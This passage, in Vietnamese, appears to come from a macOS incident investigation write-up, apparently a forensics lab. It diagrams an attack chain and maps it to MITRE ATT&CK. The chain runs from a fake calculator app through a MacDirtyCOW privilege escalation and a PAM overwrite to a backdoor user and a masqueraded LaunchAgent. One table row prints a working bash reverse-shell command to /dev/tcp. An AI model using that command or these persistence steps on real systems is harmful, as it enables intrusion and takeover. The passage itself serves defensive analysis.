    classDef yellow fill:#ffeaa7,stroke:#2d3436,stroke-width:2px,color:#000000,font-weight:bold;
    classDef green fill:#55efc4,stroke:#2d3436,stroke-width:2px,color:#000000,font-weight:bold;
    classDef root fill:#ff4757,stroke:#000000,stroke-width:4px,color:#000000,font-weight:bold;

    subgraph Phase1 ["Phase 1: Initial Access & Execution"]
        A["Nạn nhân chạy<br/>Scientific-Calculator.app"]:::green --> B["Kích hoạt Bash<br/>Reverse Shell"]:::green
    end

    subgraph Phase2 ["Phase 2: Defense Evasion & Tool Transfer"]
        B --> C["Dùng 'curl' tải<br/>'race.zip' từ C2<br/>Bypass Gatekeeper"]:::yellow
        C --> D["Giải nén & biên dịch<br/>switch_race.c"]:::yellow
        D --> E["Tạo Mach-O<br/>executable:<br/>expooo tại Desktop"]:::yellow
    end

    subgraph Phase3 ["Phase 3: Privilege Escalation"]
        E --> F["Khai thác MacDirtyCOW<br/>CVE-2022-46689<br/>qua Race Condition"]:::orange
        F --> G["Ghi đè cấu hình<br/>PAM của 'su':<br/>pam_rootok.so<br/>-> pam_permit.so"]:::orange
        G --> H((("CHIẾM QUYỀN<br/>ROOT"))):::root
    end

    subgraph Phase4 ["Phase 4: Persistence & Command and Control"]
        H --> I["Dùng sysadminctl<br/>tạo backdoor<br/>user 'loki'"]:::red
        H --> J["Bật dịch vụ SSH<br/>com.openssh.sshd"]:::red
        I -.-> K
        J -.-> K["Attacker đăng nhập<br/>qua SSH bằng 'loki'"]:::red
        K --> L["Thả payload<br/>'b4ckd00r' (Demsty)"]:::red
        L --> M["Tạo LaunchAgent<br/>giả mạo:<br/>com.appule.sysetmd.plist<br/><br/>Trỏ tới:<br/>/Users/loki/<br/>.local/bin/sysetmd"]:::red
        L --> P["Thiết lập kết nối<br/>C2: Chờ nhận<br/>lệnh từ xa"]:::red
    end

    subgraph Phase5 ["Phase 5: Post-Incident"]
        P --> N["Nạn nhân phát hiện bất thường<br/>& xóa user 'loki'"]:::green
        M --> N
        N --> O["Hệ thống tự động<br/>tạo loki.dmg"]:::green
    end
```

### 5. MITRE ATT&CK Mapping
<table style="width: 100%; border-collapse: collapse; color: #ffffff; background-color: #1e1e1e; font-family: sans-serif;">
  <thead>
    <tr style="background-color: #333333;">
      <th style="border: 1px solid #444444; padding: 10px; text-align: center; width: 15%;">Tactic</th>
      <th style="border: 1px solid #444444; padding: 10px; text-align: center; width: 25%;">Technique</th>
      <th style="border: 1px solid #444444; padding: 10px; text-align: center; width: 10%;">ID</th>
      <th style="border: 1px solid #444444; padding: 10px; text-align: center; width: 50%;">Evidence from Investigation</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Execution</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">User Execution: Malicious File</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">T1204.002</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">Nạn nhân đã tải xuống và tương tác với file độc hại <b>Scientific-Calculator.app</b>.</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Execution</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Command and Scripting Interpreter: Unix Shell</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">T1059.004</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">Payload ban đầu thực thi một <b>bash reverse shell</b> thông qua <b>/bin/bash -l &gt; /dev/tcp/192.168.1.2/4242 0&lt;&amp;1 2&gt;&amp;1</b>.</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Command and Control</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Non-Application Layer Protocol</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">T1095</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">Reverse shell payload ban đầu giao tiếp qua <b>raw TCP socket</b> (<b>/dev/tcp/192.168.1.2/4242</b>) thay vì các giao thức HTTP/DNS tiêu chuẩn.</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Defense Evasion</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Subvert Trust Controls: Gatekeeper Bypass</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">T1553.001</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">Attacker dùng <b>curl</b> để tải công cụ vì nó không gắn thuộc tính <b>com.apple.quarantine</b> mà <b>Gatekeeper</b> yêu cầu.</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Command and Control</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Ingress Tool Transfer</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">T1105</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">Attacker lợi dụng <b>curl</b> để tải <b>race.zip</b> (chứa exploit <b>MacDirtyCOW</b>) từ <b>C2 server</b> của chúng.</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Privilege Escalation</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Exploitation for Privilege Escalation</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">T1068</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">Attacker biên dịch và chạy <b>expooo</b> để khai thác lỗ hổng <b>MacDirtyCOW</b> (<b>CVE-2022-46689</b>) và ghi đè <b>PAM configuration</b>.</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Credential Access / Defense Evasion</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Modify Authentication Process: Pluggable Authentication Modules</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">T1556.003</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">Attacker chỉnh sửa file <b>PAM configuration</b> trên macOS cho lệnh <b>su</b> (thay <b>pam_rootok.so</b> bằng <b>pam_permit.so</b>) để bypass xác thực mật khẩu và chiếm <b>root shell</b>.</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Persistence</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Create Account: Local Account</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">T1136.001</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">Sau khi có được <b>root privileges</b>, attacker tạo một backdoor user mới tên <b>loki</b> thông qua lệnh <b>sysadminctl</b>.</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Lateral Movement</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Remote Services: SSH</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">T1021.004</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">Attacker bật dịch vụ <b>com.openssh.sshd</b> và thiết lập thành công một <b>SSH connection</b> tới máy.</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Persistence / Privilege Escalation</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Valid Accounts: Local Accounts</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">T1078.003</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">Attacker sử dụng tài khoản backdoor mới tạo <b>loki</b> để đăng nhập hợp lệ vào hệ thống qua <b>SSH</b>, tránh các cơ chế phát hiện bất thường thông thường.</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Defense Evasion</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Hide Artifacts: Hidden Files and Directories</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">T1564.001</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">Attacker giấu file thực thi <b>Demsty backdoor</b> cuối cùng bên trong một đường dẫn thư mục Unix bị ẩn (<b>/Users/loki/.local/bin/sysetmd</b>).</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Persistence</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Create or Modify System Process: Launch Agent</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">T1543.001</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">Attacker thả <b>LaunchAgent</b> độc hại <b>com.appule.sysetmd.plist</b> để chạy <b>b4ckdoor malware</b> mỗi khi user đăng nhập.</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Defense Evasion</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Masquerading: Match Legitimate Name or Location</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">T1036.005</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">Attacker sử dụng các tên <b>typosquatting</b> như <b>appule</b> (Apple) và <b>sysetmd</b> (systemd) cho LaunchAgent để ẩn nấp ngay trước mắt.</td>
    </tr>
    <tr>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">Discovery</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">System Information Discovery</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: center;">T1082</td>
      <td style="border: 1px solid #444444; padding: 10px; text-align: left;">Theo hành vi đã biết của <b>Demsty malware family</b> được xác định trong bộ triage, backdoor này thu thập <b>system metadata</b> (phiên bản OS, thông số phần cứng) để gửi về <b>C2 server</b>.</td>
    </tr>
  </tbody>
</table>
